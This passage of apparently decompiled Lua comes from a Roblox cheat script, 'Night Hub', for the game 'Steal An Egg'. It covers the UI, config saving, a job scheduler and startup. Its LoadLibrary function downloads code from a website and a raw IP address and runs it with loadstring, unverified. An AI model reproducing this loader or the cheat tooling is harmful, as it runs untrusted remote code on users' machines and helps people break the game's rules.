tbl25.Track = function(arg, arg2)
	tbl25.Elements[arg] = arg2
	return arg2
end

tbl25.Section = function(arg, arg2)
	arg:Section(arg2)
end

tbl25.Divider = function(arg, arg2)
	arg:Divider(arg2)
end

tbl25.Toggle = function(arg, arg2, arg3, arg4, arg5, arg6)
	local flag = arg2:match("^Mode") ~= nil

	if not flag then
		flag = (tbl2.JobKeys or {})[arg2] ~= nil or arg2 == "AutoEvents" or arg2 == "AutoHalloweenStack"
	end

	return tbl25.Track(
		arg2,
		arg:Toggle({
			Title = arg3,
			Desc = arg4,
			Icon = arg5,
			Tint = arg6,
			Flag = arg2,
			Island = flag,
			Value = tbl[arg2] == true,
			Callback = tbl25.Bind(arg2),
		})
	)
end

tbl25.Slider = function(arg, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9)
	tbl[arg2] = math.clamp(tonumber(tbl[arg2]) or arg4, arg4, arg5)

	return tbl25.Track(
		arg2,
		arg:Slider({
			Title = arg3,
			Desc = arg7,
			Icon = arg8,
			Tint = arg9,
			Flag = arg2,
			Min = arg4,
			Max = arg5,
			Step = arg6,
			Value = tbl[arg2],
			Callback = tbl25.Bind(arg2),
		})
	)
end

tbl25.Dropdown = function(arg, arg2, arg3, arg4, arg5, arg6, arg7, arg8)
	local defaults = tbl24.Defaults and tbl24.Defaults[arg2]

	if not arg5 and type(arg4) == "table" and #arg4 > 0 and not table.find(arg4, tbl[arg2]) then
		local v = tbl
		local v2, v3

		if table.find(arg4, defaults) then
			if defaults then
				local v4 = defaults
				v2 = v
				v3 = v4
			else
				v2 = v
				v3 = arg4[1]
			end
		else
			v2 = v
			v3 = arg4[1]
			v2[arg2] = v3

			return tbl25.Track(
				arg2,
				arg:Dropdown({
					Title = arg3,
					Desc = arg6,
					Icon = arg7,
					Tint = arg8,
					Flag = arg2,
					Values = arg4,
					Multi = arg5,
					Value = tbl[arg2],
					Callback = tbl25.Bind(arg2),
				})
			)
		end

		v2[arg2] = v3
	end

	return tbl25.Track(
		arg2,
		arg:Dropdown({
			Title = arg3,
			Desc = arg6,
			Icon = arg7,
			Tint = arg8,
			Flag = arg2,
			Values = arg4,
			Multi = arg5,
			Value = tbl[arg2],
			Callback = tbl25.Bind(arg2),
		})
	)
end

tbl25.Input = function(arg, arg2, arg3, arg4, arg5, arg6, arg7)
	return tbl25.Track(
		arg2,
		arg:Input({
			Title = arg3,
			Desc = arg5,
			Icon = arg6,
			Tint = arg7,
			Flag = arg2,
			Placeholder = arg4,
			Value = tbl[arg2],
			Callback = tbl25.Bind(arg2),
		})
	)
end

tbl25.Button = function(arg, arg2, arg3, arg4, arg5, arg6, arg7)
	return arg:Button({
		Title = arg2,
		Desc = arg5,
		Icon = arg6,
		Tint = arg7,
		Label = arg4 or "Chạy",
		Callback = function()
			task.spawn(arg3)
		end,
	})
end

tbl25.Paragraph = function(arg, arg2, arg3, arg4, arg5)
	return arg:Paragraph({ Title = arg2, Desc = arg3, Icon = arg4, Tint = arg5 })
end

tbl2.Notify = function(arg, arg2, arg3, arg4)
	tbl2.Log("NGON", arg .. ": " .. arg2)
	if tbl25.Library then
		tbl25.Library:Notify({
			Title = tbl25.Locale.Text(arg),
			Content = tbl25.Locale.Text(arg2),
			Icon = arg3,
			Tint = arg4,
		})
		return
	end
end

tbl24.Folder = "Night Hub V2/Steal An Egg"
tbl24.Skip = {}

tbl24.Path = function()
	return tbl24.Folder .. "/V4-" .. Players.LocalPlayer.Name .. ".json"
end

tbl24.Encode = function()
	local tbl41 = {}
	local v, v2, v3 = pairs(tbl)

	for k, v6 in v, v2, v3 do
		local kind = type(v6)

		if not tbl24.Skip[k] then
			local v10 = kind

			if v10 == "boolean" then
				tbl41[k] = v6
			elseif v10 == "number" then
				tbl41[k] = v6
			elseif v10 == "string" then
				tbl41[k] = v6
			elseif v10 == "table" then
				tbl41[k] = v6
			end
		end
	end

	local ok, result = pcall(HttpService.JSONEncode, HttpService, tbl41)
	local v6

	if ok then
		v6 = result or nil
	else
		v6 = nil
		return v6
	end

	return v6
end

tbl24.Save = function()
	if not writefile then
		return false
	end

	local v = tbl24.Encode()

	if not (v and v ~= tbl24.Last) then
		return false
	end

	if
		not pcall(function()
			if not isfolder("Night Hub V2") then
				makefolder("Night Hub V2")
			end

			if not isfolder(tbl24.Folder) then
				makefolder(tbl24.Folder)
			end

			writefile(tbl24.Path(), v)
		end)
	then
		return false
	end

	tbl24.Last = v
	return true
end

tbl24.Read = function()
	if not isfile then
		return nil
	end

	if not readfile then
		return nil
	end

	local v = tbl24.Path()

	local ok, result = pcall(function()
		local v2

		if isfile(v) then
			v2 = readfile(v) or nil
		else
			v2 = nil
			return v2
		end

		return v2
	end)

	if not ok then
		return nil
	end

	local v2 = result

	if type(v2) ~= "string" then
		return nil
	end

	if v2 == "" then
		return nil
	end
	local ok2, result2 = pcall(HttpService.JSONDecode, HttpService, v2)

	if ok2 then
		local v3 = result2
		if type(v3) == "table" then
			return v3
		end
	end

	tbl2.Log("WARN", "Cấu hình hỏng, dùng mặc định (bản cũ lưu .bad)")
	pcall(writefile, v .. ".bad", v2)
	return nil
end

tbl24.List = function(arg)
	local tbl41 = {}
	local v, v2, v3 = pairs(arg)

	for k, v6 in v, v2, v3 do
		local flag = type(k) == "number"
		local flag2, v7, v8, v9, v10

		if flag then
			flag2 = type(v6) == "string"
		else
			flag2 = flag
		end

		if flag2 then
			table.insert(tbl41, v6)
		else
			if type(k) == "string" and v6 == true then
				table.insert(tbl41, k)
			end
		end
	end

	return tbl41
end

tbl24.Load = function()
	local v = tbl24.Read()

	if not v then
		return false
	end

	local v2, v3, v4 = pairs(v)

	for k, v7 in v2, v3, v4 do
		local v8 = tbl[k]

		if v8 ~= nil then
			local v12 = v8

			if type(v12) == type(v7) then
				local v21 = tbl
				local flag = type(v7) == "table"
				local v22, v23, v24, v25, v26, v27

				if flag then
					v22 = v21

					v23 = tbl24.List(v7)
				else
					v22 = v21
					v23 = flag
				end

				v23 = v23 or v7
				v22[k] = v23
			end
		end
	end

	local num = tonumber(v.SafetyDefaultsRevision)

	if num then
		if num < 1 then
			tbl.EventInstant = false
			tbl.SafetyDefaultsRevision = 1
		end
	else
		tbl.EventInstant = false
		tbl.SafetyDefaultsRevision = 1
	end

	tbl24.Last = tbl24.Encode()
	return true
end

tbl24.Apply = function(arg)
	if tbl25.Library then
		tbl25.Library:Apply(arg)
		return
	end
end

tbl24.Reset = function()
	tbl24.Apply(tbl24.Defaults or {})
end

tbl.Theme = tbl.Theme or "Dark"
tbl.TabPosition = tbl.TabPosition or "Left"
tbl.ToggleKey = tbl.ToggleKey or "RightShift"
tbl.Console = tbl.Console == true
tbl2.Pick = function()
	local D, S = ipairs
	for M, M in D(tbl2.Jobs) do
		local D, V = pcall(M.Ready)
		S = if D then if V then if S then if M.Priority > S.Priority then M else S else M else S else S
	end
	return S
end
tbl2.Schedule = function()
	while tbl2.Running do
		tbl2.Heartbeat = os.clock()
		if tbl6.Alive() then
			local D = tbl2.Pick()
			if D then
				if tbl2.LastJob ~= D.Name then
					tbl2.Log("INFO", "Job: " .. D.Name)
					tbl2.LastJob = D.Name
				end
				tbl2.Job = D.Name
				local S = tbl2.Guard("Job " .. D.Name, D.Run)
				tbl2.Job = nil
				if not S then
					task.wait(1)
				end
			else
				tbl2.Say(tbl2.IdleReason())
				task.wait(0.3)
			end
		else
			tbl2.Say("\196\144ang ch\225\187\157 h\225\187\147i sinh")
			task.wait(1)
		end
		task.wait(0.05)
	end
end
tbl2.RunChores = function()
	local D, S = ipairs, tbl2.Chores
	for M, M in D(S) do
		local D, S = pcall(M.Ready)
		if
			D
			and S
			and tbl2.Every("Chore" .. M.Name, M.Interval or 1)
			and not (tbl2.Guard("Chore " .. M.Name, M.Run))
		then
			task.wait(0.1)
		end
	end
end

tbl2.WantsSwap = function()
	local v, v2, v3 = ipairs(tbl2.SwapNeeds)

	for _, v6 in v, v2, v3 do
		local ok, result = pcall(v6)

		if ok and result then
			return true
		end
	end

	return false
end

tbl2.Vetoed = function()
	local v, v2, v3 = ipairs(tbl2.SwapVetoes or {})

	for _, v6 in v, v2, v3 do
		local ok, result = pcall(v6)

		if ok and result then
			return true
		end
	end

	return false
end

tbl2.SwapStep = function()
	if not (tbl6.Alive()) then
		return
	end
	if os.clock() - (tbl7.ChangedAt or 0) < 1 then
		return
	end
	local D, j = tbl6.Root(), tbl11.Carrying == true
	if tbl2.Vetoed() then
		tbl7.Restore()
		return
	elseif D.Anchored then
		if not j then
			tbl7.Restore()
			return
		end
	end
	if j then
		tbl7.Swap()
		return
	elseif tbl2.WantsSwap() then
		tbl7.Swap()
		return
	end
	tbl7.Restore()
end

tbl2.LoadLibrary = function()
	local str = tostring(os.time()) .. "-" .. tostring(math.random(100000, 999999))

	for _, v3 in ipairs({
		function()
			return getgenv().NightDockSource
		end,
		function()
			return game:HttpGet("https://nighthub.site/nightdock.lua?v=" .. str)
		end,
		function()
			return game:HttpGet("https://103.69.96.168/nightdock.lua?v=" .. str)
		end,
		function()
			return isfile and isfile("NightDock.lua") and readfile("NightDock.lua")
		end,
	}) do
		local ok, result = pcall(v3)
		local v4, flag, v5, v6, v7, v8

		if ok then
			v4 = result

			flag = type(v4) == "string"
		else
			v4 = result
			flag = ok
		end

		flag = flag and #v4 > 1000
		local v9, v10, v11, v12, chunk

		if flag then
			chunk = loadstring(v4)
		else
			chunk = flag
		end

		if chunk then
			local ok2, result2 = pcall(chunk)

			if ok2 then
				local v13 = result2

				if type(v13) == "table" then
					if v13.CreateWindow then
						return v13
					end

					continue
				end

				continue
			end

			continue
		end
	end

	error("[Night Hub] không tải được giao diện")
end

tbl2.Unload = function()
	tbl2.Running = false
	tbl25.Locale.Stop()
	tbl7.Cancel()
	tbl7.Restore()

	for _, connection in ipairs(tbl2.Connections) do
		pcall(connection.Disconnect, connection)
	end

	for _, v in ipairs({ tbl20.Clear, tbl21.Stop, tbl19.Stop, tbl17.Stop, tbl11.Stop }) do
		pcall(v)
	end

	if tbl25.Library then
		tbl25.Library:Destroy()
	end
end

tbl2.Refresh = function()
	if not tbl2.StatusText then
		return
	end
	local D = tbl2.Status
	D = if tbl2.Job then tbl2.Job .. "  \194\183  " .. D else D
	D = if tbl11.LastIssue
		then if tbl11.LastIssue ~= ""
			then D .. "\10L\225\187\151i g\225\186\167n nh\225\186\165t: " .. tbl11.LastIssue
			else D
		else D
	tbl2.StatusText.SetDesc(D)
	local D = tbl2.Stats
	local S = D.Delivered or 0
	local j = S + (D.Lost or 0)
	D = j > 0
			and string.format(
				"T\225\187\137 l\225\187\135 th\195\160nh c\195\180ng: %d%% (%d/%d)",
				math.floor(S / j * 100 + 0.5),
				S,
				j
			)
		or "T\225\187\137 l\225\187\135 th\195\160nh c\195\180ng: -"
	if tbl21.StatsText and tbl2.StatsText then
		S, j = pcall(tbl21.StatsText)
		if S and j then
			tbl2.StatsText.SetDesc(D .. "\10" .. j)
		end
	end
	if tbl17.Summary and tbl2.EventText then
		S, j = pcall(tbl17.Summary)
		if S and j then
			tbl2.EventText.SetDesc(j)
		end
	end
end

tbl2.Start = function()
	tbl2.Progress("UnloadOld")
	local nightV4 = getgenv().NightV4

	if nightV4 and nightV4.Unload then
		pcall(nightV4.Unload)
	end

	local nightV42 = { Unload = tbl2.Unload }
	getgenv().NightV4 = nightV42
	tbl2.Progress("WaitGame")

	local localPlayer = Players.LocalPlayer;
	(localPlayer.Character or localPlayer.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart", 30)
	ReplicatedStorage:WaitForChild("Packages", 30):WaitForChild("Networking", 30)
	tbl2.Progress("BuildData")
	tbl4.Build()
	tbl7.Watch()
	tbl2.Progress("LoadConfig")
	tbl24.Defaults = HttpService:JSONDecode(tbl24.Encode() or "{}")
	tbl24.Load()
	tbl2.Progress("LoadUI")
	local v = tbl2.LoadLibrary()
	tbl25.Library = v
	tbl2.Progress("CreateWindow")

	local Window = v:CreateWindow({
		Title = "Night Hub",
		Subtitle = "Steal An Egg",
		Theme = tbl.Theme,
		TabPosition = tbl.TabPosition,
		Key = tbl.ToggleKey,
	})

	tbl2.Progress("BuildUI")
	tbl25.Build(Window)
	Window:Init()
	tbl25.Locale.Start(v.Gui)

	for k, v3 in pairs(tbl25.After) do
		if tbl[k] ~= nil and not tbl25.Modes[k] then
			pcall(v3, tbl[k])
		end
	end

	tbl2.Progress("StartLoops")
	task.spawn(tbl15.SyncGameSell)
	task.spawn(tbl2.Schedule)
	tbl2.Loop(0.25, tbl2.RunChores, "RunChores")
	tbl2.Loop(0.2, tbl2.SwapStep, "SwapStep")
	tbl2.Loop(0.5, tbl7.GuardPortal, "GuardPortal")
	tbl2.Loop(1, tbl2.Refresh, "Refresh")
	tbl2.Loop(5, tbl24.Save, "SaveConfig")
	tbl2.Loop(0.1, tbl22.CommandPoll, "CommandPoll")
	tbl2.Loop(0.1, tbl22.BroadcastPoll, "BroadcastPoll")
	task.spawn(tbl22.Execute)
	tbl2.Progress("Running")
	tbl2.Notify("Night Hub", "Đã tải xong", "moon-star", "Indigo")
end

tbl2.Watchdog = function()
	while tbl2.Running do
		task.wait(5)
		local n = os.clock() - (tbl2.Heartbeat or os.clock())
		local n2 = os.clock() - (tbl2.PhaseAt or os.clock())

		if tbl2.Phase ~= "Running" and n2 > 45 then
			tbl2.Fault("Watchdog boot", "phase " .. tostring(tbl2.Phase) .. " đứng " .. math.floor(n2) .. "s")
		elseif tbl2.Phase == "Running" then
			if n > 80 then
				tbl2.Fault("Watchdog scheduler", "heartbeat đứng " .. math.floor(n) .. "s")
			end
		end
	end
end

task.spawn(tbl2.Watchdog)
tbl2.Guard("Boot", tbl2.Start)
